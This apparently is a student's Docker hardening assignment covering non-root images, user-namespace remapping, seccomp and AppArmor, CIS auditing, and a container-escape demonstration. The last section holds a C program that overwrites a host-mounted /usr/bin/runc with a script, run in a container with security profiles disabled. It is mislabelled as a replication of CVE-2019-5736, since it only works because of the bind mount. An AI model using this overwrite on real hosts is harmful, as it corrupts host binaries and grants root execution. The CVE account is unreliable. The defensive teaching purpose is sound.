## Q1. Build and run a Docker image with a non-root user. 

Non root mode in Docker can be achieved by creating a Dockerfile that specifies a non-root user. Here’s an example:

```Dockerfile
FROM python:3.12-slim

RUN groupadd -r kushal && useradd -r -g kushal kushal

WORKDIR /app
COPY ./requirements.txt app/
COPY . /app
RUN pip install -r requirements.txt
RUN chown -R kushal:kushal /app
USER kushal
CMD ["python", "main.py"]

``` 
[Reference Code](code/Dockerfile)

To acheive this, you need to follow these steps:
1. Create a Dockerfile with required base image.
2. Create a non-root user and group. using `useradd` and `groupadd`.
3. Set the working directory using `WORKDIR`.
4. Copy the necessary files into the container.
5. build the container.
![non root user](./materials/noroot.png)
check the user using `whoami` command inside the container.
![Whoami](./materials/whoami.png)
check `/etc/passwd` file to see the user details.
![alt text](./materials/passwd.png)

## Q2. Explain users-remapping in detail and mention what sort of vulnerabilities or exploitation does it prevent and how it can be done.
User namespace remapping in Docker, also known as `userns-remap`, provides a security feature where container users are mapped to different, less privileged users on the host system. This helps isolate containers and mitigate potential security risks if a container is compromised.

To use user namespace remapping, you need to enable it in the Docker daemon configuration. Here’s how you can do it:
1. **Edit the Docker Daemon Configuration**: 
 - Open or create the `/etc/docker/daemon.json` file and add the following configuration:

   ```json
   {
     "userns-remap": "default"
   }
   ```
![alt text](/materials/etc.png)
- Restart your Docker service to apply the changes:

```bash
   sudo systemctl restart docker
```
![alt text](./materials/userns.png)
![alt text](./materials/id.png)

**Simulating a Vulnerability** :

**Before using user namespace remapping**: 
Let us suppose you have a Docker container, which is mounted to certain directories on the host system. and you have a low privilegde user inside the host system. Due to docker namespace if a low privilaged user outside container is mapped to root inside the container, it can lead to privilage escalation. For example we have mounted `/host-data` directory of host system to `/mnt` of the container. If attacker gains access to the container and runs a command it could potentially modify files in the `/host-data` directory, leading to a compromise of the host system.
![alt text](./materials/Host-data-compermize.png)

**after using user namespace remapping**:
With user namespace remapping enabled, the container's root user is mapped to a non-root user on the host system. This means that even if an attacker gains access to the container and tries to modify files in the `/host-data` directory, they will not have the necessary permissions to do so, thus preventing potential exploitation.

![alt text](./materials/mapping.png)
as we see in the image above now the root user inside the container is mapped to a non-root user outside the container. and they have no access to the host system directories.

lets check the container uid and gid using `id` command.

## Q3. Create a custom seccomp or AppArmor profile and apply it to the container.

Secure computing mode (seccomp) is a Linux kernel feature. You can use it to restrict the actions available within the container. The seccomp() system call operates on the seccomp state of the calling process. You can use this feature to restrict your application's access. 
[Reference link to Docker hub](https://docs.docker.com/engine/security/seccomp/)

Let us take an example, in the example i have commented out the `mkdir` syscall, which is used to create directories. This means that the container will not be able to create directories, which can be useful for security purposes.
![seccomp](./materials/nomkdir.png)
you can use this seccomp profile by running the container with the `--security-opt` flag:

```bash
docker run --security-opt seccomp=/path/to/seccomp-profile.json your-image
```
**Apparmor** is another Linux kernel security module that provides a mandatory access control (MAC) framework. It allows you to restrict the capabilities of processes based on profiles. AppArmor profiles can be used to limit the actions that a container can perform, similar to seccomp.But AppAmor is only available on Ubuntu and Debian-based systems.
[Reference link to Docker hub](https://docs.docker.com/engine/security/apparmor/)

## Q4. Perform audit scanning against existing containers and make an improvement of obtained CIS score.
The Center for Internet Security (CIS) researches best practices for cybersecurity in containerized environments. CIS publishes the Docker CIS Benchmark, a comprehensive list of best practices that can help you secure Docker containers in production.

installing `docker-bench-security` tool 
```shell
❯ git clone https://github.com/docker/docker-bench-security.git
cd docker-bench-security
sudo sh docker-bench-security.sh

```

The Docker CIS Benchmark focuses on ensuring Docker containers runtimes are configured as securely as possible. You can download the full Docker CIS Benchmark for free from the Center for Internet Security.
[Reference](https://www.aquasec.com/cloud-native-academy/docker-container/docker-cis-benchmark/#:~:text=What%20is%20Docker%20CIS%20Benchmark,Anchore)
![alt text](./materials/CSI1.png)
![alt text](./materials/swarmCSI.png)

Here we can see Audit benchmark results of docker and services running by docker. The CIS score is a measure of how well the Docker environment adheres to the best practices outlined in the Docker CIS Benchmark. A higher score indicates better security practices.

improving `2.2` from our audit report:
![alt text](./materials/2.2.png)

after editing `/etc/docker/daemon.json` file to include the `{icc: false}` option, we can see that the CIS score has improved.

![alt text](./materials/improved.png)

Improving the CIS score involves implementing the recommendations provided in the Docker CIS Benchmark. [Follow this link for more details](https://www.aquasec.com/cloud-native-academy/docker-container/docker-cis-benchmark/#:~:text=What%20is%20Docker%20CIS%20Benchmark,Anchore)
## Q5. Research and replicate a real world docker container escape(as example CVE-2019-5736 ) write a PoC and mitigation steps

According to the CVE-2019-5736, a vulnerability was discovered in the runc component of Docker, which allowed an attacker to execute arbitrary code on the host system by exploiting a flaw in the way runc handled container processes. This vulnerability could lead to a container escape, allowing an attacker to gain root access to the host system. 
To replicate this vulnerability, you can follow these steps:

This vulnerability allows a malicious container to overwrite runc — the low-level binary used by Docker to create containers.

**Docker runs containers using runc.**

If a container can overwrite /usr/bin/runc on the host, then it can replace it with a malicious script.

The next time Docker tries to start a container, it runs your script as root on the host.

### Steps to Replicate CVE-2019-5736
- Run a ubuntu container with the following command:
```bash
docker run -it --rm \
  --cap-add=SYS_PTRACE --cap-add=SYS_ADMIN \
  --security-opt apparmor=unconfined \
  --security-opt seccomp=unconfined \
  -v /usr/bin/runc:/usr/bin/runc \
  ubuntu:18.04
```
the above command mounts the host's `/usr/bin/runc` into the container, allowing the container to modify it.

Inside container create a C program that will overwrite the runc binary:

```c
#include <fcntl.h>
#include <unistd.h>
#include <string.h>

int main() {
    const char *payload = "#!/bin/bash\nid > /tmp/pwned\n";
    int fd = open("/usr/bin/runc", O_WRONLY | O_TRUNC);
    if (fd == -1) return 1;
    write(fd, payload, strlen(payload));
    close(fd);
    return 0;
}
```
this program opens the `/usr/bin/runc` file and writes a simple bash script that executes `id` command to `/tmp/pwned` file.
`O_WRONLY | O_TRUNC` opens the file for writing and truncates it to zero length, effectively replacing the original runc binary with our payload.

![alt text](./materials/corrupt.png)

The malicious payload is written to the `/usr/bin/runc` file, effectively replacing the original runc binary with our payload. and the runc binary is now corrupted.
![alt text](./materials/corrupt2.png)

we can see that their was no file before we run docker run command in /tmp/pwned file. After running the container, we can see that the `/tmp/pwned` file is created and contains the output of the `id` command, which shows that the container has successfully escaped to the host system.

## Mitigation Steps

- This issue was fixed in runc version 1.0.0-rc6, and ubuntu 18.04+ so the best mitigation is to update runc to the latest version.
- Use the `--no-new-privileges` flag when running containers to prevent privilege escalation.
- Use the `--read-only` flag to make the container's filesystem read-only, preventing modifications to critical files like `/usr/bin/runc`.
- Use AppArmor or SELinux to enforce mandatory access control policies on containers, limiting their ability to modify host files.
